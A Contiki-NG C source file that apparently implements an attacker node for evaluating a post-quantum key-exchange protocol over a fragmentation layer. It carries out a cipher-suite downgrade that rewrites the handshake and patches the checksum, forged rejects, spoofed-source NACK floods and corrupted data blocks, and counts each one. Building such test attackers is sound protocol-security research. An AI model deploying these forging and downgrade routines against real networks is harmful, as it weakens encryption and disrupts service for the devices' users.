#include "pqcw-attack.h"

#include <stdio.h>
#include <string.h>

#include "contiki.h"
#include "net/ipv6/simple-udp.h"
#include "net/ipv6/tcpip.h"
#include "net/ipv6/uip-ds6.h"
#include "net/ipv6/uip.h"
#include "net/ipv6/uipbuf.h"
#include "net/netstack.h"
#include "sys/node-id.h"

#include "common/pqcw.h"
#include "transport/pqfrag.h"

pqcw_atk_stats_t pqcw_atk_stats;

static uint8_t atk_mode;
static uint16_t atk_port;
static struct simple_udp_connection atk_udp;

/* Pending forged reject (built from the observed M1, sent outside the
   IPv6 output path because uip_buf is in use there). */
static uip_ipaddr_t fr_dst;
static uint16_t fr_sid, fr_epoch;
static uint8_t fr_static_level;

/* Spoofed-source forgeries (Experiment G), queued in the output hook and
   injected from the attacker process. */
#define FQ_N 8u
#define FQ_MAX 400u
typedef struct {
  uip_ipaddr_t src, dst;
  uint16_t len;
  uint8_t direct;          /* dst is our neighbour (the initiator): send on-link */
  uint8_t p[FQ_MAX];
} forge_t;
static forge_t fq[FQ_N];
static uint8_t fq_head, fq_cnt, in_forge;

PROCESS(pqcw_atk_process, "pqcw attacker");
PROCESS(pqcw_forge_process, "pqcw forger");

static forge_t *fq_push(void) {
  forge_t *f;
  if(fq_cnt == FQ_N) {
    pqcw_atk_stats.forge_dropped++;
    return NULL;
  }
  f = &fq[(fq_head + fq_cnt) % FQ_N];
  fq_cnt++;
  return f;
}

/* Builds IPv6 + UDP around f->p in uip_buf and sends it: upward through the
   normal routing path (RPL adds its extension header), to the adjacent
   initiator directly on-link. */
static void forge_send(const forge_t *f) {
  uint16_t ulen = (uint16_t)(UIP_UDPH_LEN + f->len);
  uipbuf_clear();
  memset(uip_buf, 0, UIP_IPUDPH_LEN);
  UIP_IP_BUF->vtc = 0x60;
  UIP_IP_BUF->proto = UIP_PROTO_UDP;
  UIP_IP_BUF->ttl = 64;
  uip_ipaddr_copy(&UIP_IP_BUF->srcipaddr, &f->src);
  uip_ipaddr_copy(&UIP_IP_BUF->destipaddr, &f->dst);
  UIP_UDP_BUF->srcport = UIP_HTONS(atk_port);
  UIP_UDP_BUF->destport = UIP_HTONS(atk_port);
  UIP_UDP_BUF->udplen = UIP_HTONS(ulen);
  memcpy(uip_buf + UIP_IPUDPH_LEN, f->p, f->len);
  uip_len = UIP_IPUDPH_LEN + f->len;
  uipbuf_set_len_field(UIP_IP_BUF, (uint16_t)(uip_len - UIP_IPH_LEN));
  UIP_UDP_BUF->udpchksum = 0;
  UIP_UDP_BUF->udpchksum = ~(uip_udpchksum());
  if(UIP_UDP_BUF->udpchksum == 0) {
    UIP_UDP_BUF->udpchksum = 0xffff;
  }
  in_forge = 1;
  if(f->direct) {
    uip_lladdr_t ll;
    uip_ds6_set_lladdr_from_iid(&ll, &f->dst);
    tcpip_output(&ll);
    uipbuf_clear();
  } else {
    tcpip_ipv6_output();
  }
  in_forge = 0;
}

/* Queues the Experiment G forgeries for one forwarded DATA block. `pl` is
   the PQ-Frag datagram, `down` is set when it travels towards the
   initiator (our on-link neighbour). */
static void forge_for_block(const uint8_t *pl, uint16_t pl_len, int down) {
  forge_t *f;
  uint8_t flags = pl[0] & 0x0F, cnt = pl[5], idx = pl[4];
  int guarded = (flags & PQF_F_GUARD) != 0;
  unsigned off = PQF_HDR_LEN + (guarded ? PQF_GUARD_EXT : 0u);

  pqcw_atk_stats.data_seen++;
  if((atk_mode & PQCW_ATK_POISON) && idx + 1u < cnt && pl_len > off && pl_len <= FQ_MAX &&
     (f = fq_push()) != NULL) {
    /* Corrupted look-ahead copy of block idx + 1 to the receiver. */
    uip_ipaddr_copy(&f->src, &UIP_IP_BUF->srcipaddr);
    uip_ipaddr_copy(&f->dst, &UIP_IP_BUF->destipaddr);
    f->direct = (uint8_t)down;
    f->len = pl_len;
    memcpy(f->p, pl, pl_len);
    f->p[0] = (uint8_t)((PQF_T_DATA << 4) | (flags & ~PQF_F_END_OF_ROUND));
    f->p[4] = (uint8_t)(idx + 1u);
    for(unsigned i = off; i < pl_len; i++) {
      f->p[i] ^= 0xA5;
    }
    pqcw_atk_stats.data_forged++;
    pqcw_atk_stats.forged_bytes += pl_len;
  }
  if((atk_mode & PQCW_ATK_NACK_FLOOD) && (flags & PQF_F_END_OF_ROUND)) {
    /* Forged NACKs "from the receiver" to the sender, requesting all blocks. */
    unsigned bl = (cnt + 7u) / 8u, e = guarded ? PQF_GUARD_ECHO : 0u;
    for(unsigned n = 0; n < PQCW_ATK_FLOOD_N; n++) {
      if((f = fq_push()) == NULL) {
        break;
      }
      uip_ipaddr_copy(&f->src, &UIP_IP_BUF->destipaddr);
      uip_ipaddr_copy(&f->dst, &UIP_IP_BUF->srcipaddr);
      f->direct = (uint8_t)!down;
      memcpy(f->p, pl, PQF_HDR_LEN);
      f->p[0] = (uint8_t)((PQF_T_NACK << 4) | (guarded ? PQF_F_GUARD : 0u));
      f->p[4] = 0;
      if(guarded) {
        memcpy(f->p + PQF_HDR_LEN, pl + PQF_HDR_LEN, PQF_GUARD_ECHO); /* anchor echo */
      }
      f->p[PQF_HDR_LEN + e] = (uint8_t)bl;
      memset(f->p + PQF_HDR_LEN + e + 1, 0, bl);
      for(unsigned i = 0; i < cnt; i++) {
        f->p[PQF_HDR_LEN + e + 1 + i / 8] |= (uint8_t)(1u << (i % 8));
      }
      f->len = (uint16_t)(PQF_HDR_LEN + e + 1 + bl);
      pqcw_atk_stats.nack_forged++;
      pqcw_atk_stats.forged_bytes += f->len;
    }
  }
  if(fq_cnt) {
    process_poll(&pqcw_forge_process);
  }
}

/* RFC 1624 incremental checksum update for one changed 16-bit word. */
static uint16_t csum_update(uint16_t hc, uint16_t m_old, uint16_t m_new) {
  uint32_t s = (uint16_t)~hc + (uint16_t)~m_old + (uint32_t)m_new;
  s = (s & 0xFFFFu) + (s >> 16);
  s = (s & 0xFFFFu) + (s >> 16);
  return (uint16_t)~s;
}

static enum netstack_ip_action atk_output(const linkaddr_t *localdest) {
  uint8_t proto;
  uint8_t *udp;
  uint8_t *pl;
  uint16_t pl_len, csum, w_old, w_new;

  if(atk_mode == PQCW_ATK_NONE || in_forge) {
    return NETSTACK_IP_PROCESS;
  }
  udp = uipbuf_get_last_header(uip_buf, uip_len, &proto);
  if(udp == NULL || proto != UIP_PROTO_UDP || udp + 8 > uip_buf + uip_len) {
    return NETSTACK_IP_PROCESS;
  }
  if(pqcw_get16(udp + 2) != atk_port) {
    return NETSTACK_IP_PROCESS;
  }
  pl = udp + 8;
  pl_len = (uint16_t)(uip_buf + uip_len - pl);
  if((atk_mode & (PQCW_ATK_NACK_FLOOD | PQCW_ATK_POISON)) && pl_len >= PQF_HDR_LEN &&
     (pl[0] >> 4) == PQF_T_DATA && !uip_ds6_is_my_addr(&UIP_IP_BUF->srcipaddr)) {
    /* Forwarded towards the initiator iff the next hop is its destination. */
    uip_lladdr_t ll;
    uip_ds6_set_lladdr_from_iid(&ll, &UIP_IP_BUF->destipaddr);
    forge_for_block(pl, pl_len,
                    localdest != NULL && linkaddr_cmp((const linkaddr_t *)&ll, localdest));
  }
  /* PQ-Frag DATA block 0 carrying a KA_INIT handshake header. */
  if(pl_len < PQF_HDR_LEN + PQCW_HDR_LEN || (pl[0] >> 4) != PQF_T_DATA || pl[4] != 0 ||
     (pl[PQF_HDR_LEN] & 0x0F) != PQCW_T_KA_INIT) {
    return NETSTACK_IP_PROCESS;
  }
  pqcw_atk_stats.m1_seen++;

  if((atk_mode & PQCW_ATK_TAMPER_SUITE) && pqcw_atk_stats.m1_tampered == 0) {
    uint16_t off = (uint16_t)(PQF_HDR_LEN + 1 + 8); /* suite byte, from the UDP header */
    uint16_t woff = (uint16_t)(off & ~1u);
    w_old = pqcw_get16(udp + woff);
    udp[off] = (uint8_t)(udp[off] & 0x3F); /* Le := ML-KEM-512 */
    w_new = pqcw_get16(udp + woff);
    csum = pqcw_get16(udp + 6);
    pqcw_put16(udp + 6, csum_update(csum, w_old, w_new));
    pqcw_atk_stats.m1_tampered++;
    printf("PQCW_ATK id=%u action=tamper_suite sid=%u\n", node_id,
           pqcw_get16(pl + PQF_HDR_LEN + 2));
  }
  if(atk_mode & PQCW_ATK_FORGE_REJECT) {
    uip_ipaddr_copy(&fr_dst, &UIP_IP_BUF->srcipaddr);
    fr_sid = pqcw_get16(pl + PQF_HDR_LEN + 2);
    fr_epoch = pqcw_get16(pl + PQF_HDR_LEN + 4);
    fr_static_level = (uint8_t)((pl[PQF_HDR_LEN + 1] >> 4) & 0x03);
    process_poll(&pqcw_atk_process);
  }
  return NETSTACK_IP_PROCESS;
}

static struct netstack_ip_packet_processor atk_processor = {
  .process_input = NULL,
  .process_output = atk_output,
};

PROCESS_THREAD(pqcw_atk_process, ev, data)
{
  static uint8_t buf[PQF_HDR_LEN + PQCW_HDR_LEN + 2];
  pqcw_hdr_t h;
  (void)data;
  PROCESS_BEGIN();
  while(1) {
    PROCESS_WAIT_EVENT_UNTIL(ev == PROCESS_EVENT_POLL);
    /* PQ-Frag single-block DATA message (msg_id 14 is never used by the
       responder in these runs) carrying KA_REJECT(BELOW_FLOOR, ML-KEM-512). */
    buf[0] = (uint8_t)((PQF_T_DATA << 4) | PQF_F_END_OF_ROUND);
    pqcw_put16(buf + 1, fr_sid);
    buf[3] = (uint8_t)(14u << 4);
    buf[4] = 0;
    buf[5] = 1;
    h.type = PQCW_T_REJECT;
    h.level = PQCW_L512;
    h.static_level = fr_static_level;
    h.session_id = fr_sid;
    h.epoch = fr_epoch;
    pqcw_hdr_write(buf + PQF_HDR_LEN, &h);
    buf[PQF_HDR_LEN + PQCW_HDR_LEN] = PQCW_REJ_LEVEL_BELOW_FLOOR;
    buf[PQF_HDR_LEN + PQCW_HDR_LEN + 1] = PQCW_L512;
    simple_udp_sendto(&atk_udp, buf, sizeof(buf), &fr_dst);
    pqcw_atk_stats.rejects_forged++;
    printf("PQCW_ATK id=%u action=forge_reject sid=%u min_level=512\n", node_id, fr_sid);
  }
  PROCESS_END();
}

PROCESS_THREAD(pqcw_forge_process, ev, data)
{
  (void)data;
  PROCESS_BEGIN();
  while(1) {
    PROCESS_WAIT_EVENT_UNTIL(ev == PROCESS_EVENT_POLL);
    while(fq_cnt) {
      forge_send(&fq[fq_head]);
      fq_head = (uint8_t)((fq_head + 1u) % FQ_N);
      fq_cnt--;
    }
  }
  PROCESS_END();
}

void pqcw_atk_enable(uint8_t mode, uint16_t udp_port) {
  static int registered;
  atk_mode = mode;
  atk_port = udp_port;
  if(!registered) {
    /* Same port as the protocol socket (uIP matches the remote port); the
       protocol socket is registered first, so it still receives all input. */
    simple_udp_register(&atk_udp, udp_port, NULL, udp_port, NULL);
    netstack_ip_packet_processor_add(&atk_processor);
    process_start(&pqcw_atk_process, NULL);
    process_start(&pqcw_forge_process, NULL);
    registered = 1;
  }
}
